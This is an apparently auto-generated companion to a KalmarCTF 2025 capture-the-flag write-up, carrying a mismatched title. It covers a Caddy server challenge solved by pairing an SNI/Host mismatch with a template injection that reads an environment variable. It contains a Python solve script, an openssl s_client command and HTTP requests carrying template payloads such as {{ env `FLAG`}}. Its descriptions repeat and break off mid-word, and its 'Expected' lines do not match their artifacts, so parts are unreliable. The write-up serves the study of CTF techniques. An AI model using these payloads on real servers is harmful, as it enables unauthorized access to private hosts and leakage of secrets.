# Very Serious Cryptography

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DAF218B4D16A365D`
> Repository: CUCTF/ctf-writeups
> Original path: kalmarctf-2025/web/Ez ⛳ v3/Readme.md
> Source: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/kalmarctf-2025/web/Ez%20⛳%20v3/Readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Kalmarctf 2025
**Difficulty:** 

## Description

Challenge Description Artifacts: Caddyfile: The Caddyfile used to configure the Caddy server. Dockerfile: The Dockerfile used to build the Caddy server image. docker-compose.yml: The docker-compose file used to run the Caddy server. request.txt: The request payload used to exploit the template injection vulnerability. solve.py: The Python script used to exploit the malformed TLS cert checking and send the request and get the flag.

## Concept

Challenge Description Artifacts: Caddyfile: The Caddyfile used to configure the Caddy server. Dockerfile: The Dockerfile used to build the Caddy server image. docker-compose.yml: The docker-compose file used to run the Caddy server. request.txt: The request payload used to exploit the template injection vulnerability. solve.py: The Python script used to exploit the malformed TLS cert checking and send the request and get the flag.

## Objective

Reproduce the documented solution for Very Serious Cryptography and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Caddy
- Caddy (command 2)
- TLS
- 1. TLS certificate checking

## Tools

python, strings, file, openssl, docker, dig

## Phases

### analysis: Caddy

Caddy is a web server, written in go, designed to be simple to configure and deploy. It is defined from a Caddyfile, which defines its configuration settings, as well as endpoints. This is an example of a configuration of a server in a caddyfile: Looking at the slightly more complex caddyfile in this challenge, we can see more details: public.caddy.chal-kalmarc.tf: This is the public landing page, which will respond to any requests with "PUBLIC LANDING PAGE. NO FUN HERE." private.caddy.chal-kalm

Documented artifact:
public.caddy.chal-kalmarc.tf {
        tls internal
        route /hello {
                respond "Hello!" 
        }
}

**Expected:** returns the IP address of the request, useful for checking that fetch is actually making a request from localhost.

### analysis: Caddy (command 2)

Caddy is a web server, written in go, designed to be simple to configure and deploy. It is defined from a Caddyfile, which defines its configuration settings, as well as endpoints. This is an example of a configuration of a server in a caddyfile: Looking at the slightly more complex caddyfile in this challenge, we can see more details: public.caddy.chal-kalmarc.tf: This is the public landing page, which will respond to any requests with "PUBLIC LANDING PAGE. NO FUN HERE." private.caddy.chal-kalm

Documented artifact:
{
        debug
        servers  {
                strict_sni_host insecure_off
        }
}

*.caddy.chal-kalmarc.tf {
        tls internal
        redir public.caddy.chal-kalmarc.tf
}

public.caddy.chal-kalmarc.tf {
        tls internal
        respond "PUBLIC LANDING PAGE. NO FUN HERE."
}

private.caddy.chal-kalmarc.tf {
        # Only admin with local mTLS cert can access
        tls internal {
                client_auth {
                        mode require_and_verify
                        trust_pool pki_root {
                                authority local
                        }
                }
        }

        # ... and you need to be on the server to get the flag
        route /flag {
                @denied1 not remote_ip 127.0.0.1
                respond @denied1 "No ..."

                # To be really really sure nobody gets the flag
                @denied2 `1 == 1`
                respond @denied2 "Would be too easy, right?"

**Expected:** returns the IP address of the request, useful for checking that fetch is actually making a request from localhost.

### analysis: TLS

TLS is a protocol that is used to authenticate sides of a connection, then encrypt traffic between them. When you send a HTTPS request to a server for the first time, a TLS handshake is performed, which includes the following steps, somewhat simplified: 1. The client sends a "ClientHello" message to the server, which includes the TLS version and available cipher suites. 2. The server responds with a "ServerHello" message, which includes the TLS version and cipher suites. 3. The server sends its

Documented artifact:
# Only admin with local mTLS cert can access
        tls internal {
                client_auth {
                        mode require_and_verify
                        trust_pool pki_root {
                                authority local
                        }
                }
        }

### analysis: 1. TLS certificate checking

The first is related to the TLS certificate checking. At the top of the Caddyfile, we can see the following line: HTTPS requests use a different field called the Host header for the same purpose, and in the vast majority of cases, these two fields are the same. However, in this case, the SNI field is not checked against the Host header. To attack this vulnerability, we use the following steps: 1. Send the ClientHello message to the server, with the SNI field set to public.caddy.chal-kalmarc.tf 2

Documented artifact:
servers  {
                strict_sni_host insecure_off
        }

### exploitation: Caddy Template Injection

The second vulnerability is a template injection vulnerability in the Caddy server. Before fully exploring the real vurnabilitiy, is is useful to explore the red herring in the /flag vurnability The second check is a 1\==1 check, which is impossible to bypass. Thus, the /flag endpoint can never return the flag, and is only a red herring to get us to play around with the /fetch endpoint and remind us that the flag is stored in an environment variable. Now, for the actual template injection vulner

Documented artifact:
route /flag {
    @denied1 not remote_ip 127.0.0.1
    respond @denied1 "No ..."

    # To be really really sure nobody gets the flag
    @denied2 `1 == 1`
    respond @denied2 "Would be too easy, right?"

    # Okay, you can have the flag:
    respond {$FLAG}
}

**Expected:** HTTP/1.1 500 Internal Server Error

### exploitation: Caddy Template Injection (command 2)

The second vulnerability is a template injection vulnerability in the Caddy server. Before fully exploring the real vurnabilitiy, is is useful to explore the red herring in the /flag vurnability The second check is a 1\==1 check, which is impossible to bypass. Thus, the /flag endpoint can never return the flag, and is only a red herring to get us to play around with the /fetch endpoint and remind us that the flag is stored in an environment variable. Now, for the actual template injection vulner

```bash
openssl s_client -connect 127.0.0.1:443 -servername public.caddy.chal-kalmarc.tf -quiet
GET /headers HTTP/1.1
Host: private.caddy.chal-kalmarc.tf
ip: {{.ClientIP}}
```

**Expected:** HTTP/1.1 500 Internal Server Error

### exploitation: Caddy Template Injection (command 3)

The second vulnerability is a template injection vulnerability in the Caddy server. Before fully exploring the real vurnabilitiy, is is useful to explore the red herring in the /flag vurnability The second check is a 1\==1 check, which is impossible to bypass. Thus, the /flag endpoint can never return the flag, and is only a red herring to get us to play around with the /fetch endpoint and remind us that the flag is stored in an environment variable. Now, for the actual template injection vulner

Documented artifact:
{
  "Ip": [
    "{{.ClientIP}}"
  ]
}

**Expected:** HTTP/1.1 500 Internal Server Error

### exploitation: Exploit

Exploit overview: The exploit works by first exploiting the malformed TLS certificate checking to get access to the private host, then using the template injection vulnerability to get the flag. Exploit mitigation considerations: The TLS handshake must be done with the public server before sending the request to the private server. The /flag endpoint is a red herring, we must find an alternative method to get the flag. The template injection vulnerability is mitigated by the server escaping doub

```python
#!/usr/bin/env python3
import socket
import ssl

# Server details
server_host = "127.0.0.1"
server_port = 443
sni_hostname = "public.caddy.chal-kalmarc.tf"

# Read the request content from file
with open("request.txt", "r") as f:
    request_content = f.read().strip() + "\r\n"

# Create SSL context, insures they python doesent get in our way for sending this malformed request (ssl cert and hostname check)
context = ssl.create_default_context()
context.check_hostname = False
context.verify_mode = ssl.CERT_NONE  # Skip certificate verification (like -k option)

# Create socket and connect
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.settimeout(10)  # 10 second timeout

# Wrap socket with SSL
ssl_sock = context.wrap_socket(sock, server_hostname=sni_hostname)

try:
    # Connect to server
    ssl_sock.connect((server_host, server_port))
    
    # Send HTTP request
    ssl_sock.send(request_content.encode() + b'\r\n')
    
    # Receive response
    response = b''
    while True:
        chunk = ssl_sock.recv(4096)
        if not chunk:
            break
        response += chunk
    
    # Print response
    print(response.decode('utf-8', errors='ignore'))

except Exception as e:
    print(f"Error: {e}")

finally:
    # Close the connection
    ssl_sock.close()
```

### exploitation: Exploit (command 2)

Exploit overview: The exploit works by first exploiting the malformed TLS certificate checking to get access to the private host, then using the template injection vulnerability to get the flag. Exploit mitigation considerations: The TLS handshake must be done with the public server before sending the request to the private server. The /flag endpoint is a red herring, we must find an alternative method to get the flag. The template injection vulnerability is mitigated by the server escaping doub

Documented artifact:
GET /fetch/headers HTTP/1.1
Host: private.caddy.chal-kalmarc.tf
User-Agent: Mozilla/5.0 
Accept: */*
Connection: close
intended_exploit: {{ env `FLAG`}}
goofy_exploit: {{ .Req.Header.Flag | toString  | substr 1 5 | env}}
flag: FLAG

### exploitation: Exploit (command 3)

Exploit overview: The exploit works by first exploiting the malformed TLS certificate checking to get access to the private host, then using the template injection vulnerability to get the flag. Exploit mitigation considerations: The TLS handshake must be done with the public server before sending the request to the private server. The /flag endpoint is a red herring, we must find an alternative method to get the flag. The template injection vulnerability is mitigated by the server escaping doub

Documented artifact:
{
  "Accept": [
    "*/*"
  ],
  "Accept-Encoding": [
    "identity"
  ],
  "Caddy-Templates-Include": [
    "1"
  ],
  "Connection": [
    "close"
  ],
  "Flag": [
    "FLAG"
  ],
  "Goofy_exploit": [
    "<REDACTED_FLAG>"
  ],
  "Intended_exploit": [
    "<REDACTED_FLAG>"
  ],
  "User-Agent": [
    "Mozilla/5.0"
  ]
}

### analysis: Configuration Notes

To run the server locally, you will need to install docker and docker-compose. Then, run the following command in the same directory as the docker-compose.yml file: This will build the server image and start the server. You can then run the python script to exploit the vulnerability and get the flag.

```bash
docker-compose up --build
```

### analysis: Configuration Notes (command 2)

To run the server locally, you will need to install docker and docker-compose. Then, run the following command in the same directory as the docker-compose.yml file: This will build the server image and start the server. You can then run the python script to exploit the vulnerability and get the flag.

```bash
python3 solve.py
```

## Source

- Repository: `CUCTF/ctf-writeups`
- Path: `kalmarctf-2025/web/Ez ⛳ v3/Readme.md`
- Commit: `735ab9bae56924b6ef14323a8f57b96076d0c19c`
- URL: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/kalmarctf-2025/web/Ez%20⛳%20v3/Readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
